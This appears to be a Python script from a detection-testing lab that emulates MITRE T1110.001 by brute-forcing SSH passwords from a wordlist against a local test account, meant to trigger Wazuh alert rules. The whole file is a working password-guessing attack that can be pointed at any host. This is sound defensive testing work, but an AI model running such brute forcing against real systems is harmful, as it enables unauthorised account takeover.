"""T1110.001 — Brute Force: Password Guessing over SSH.

Fires a series of failed attempts followed by the correct credential.
Generates Wazuh rules 5710 (SSH login failed) + 5720 (brute force detected).
"""
import time
import paramiko
from pathlib import Path

TARGET_HOST = "localhost"
TARGET_PORT = 2222
TARGET_USER = "victim"

WORDLIST = (Path(__file__).parent.parent / "wordlists" / "passwords.txt").read_text().splitlines()


def _try(host, port, user, pw):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(host, port=port, username=user, password=pw,
                  timeout=3, look_for_keys=False, allow_agent=False)
        c.close()
        return True
    except paramiko.AuthenticationException:
        return False
    except Exception:
        return False
    finally:
        c.close()


def run():
    failures = 0
    for pw in WORDLIST:
        ok = _try(TARGET_HOST, TARGET_PORT, TARGET_USER, pw)
        if ok:
            print(f"    [+] SSH brute-force success: {TARGET_USER}:{pw}")
            return
        failures += 1
        time.sleep(0.4)
    print(f"    [!] {failures} SSH failures logged (alert generated)")
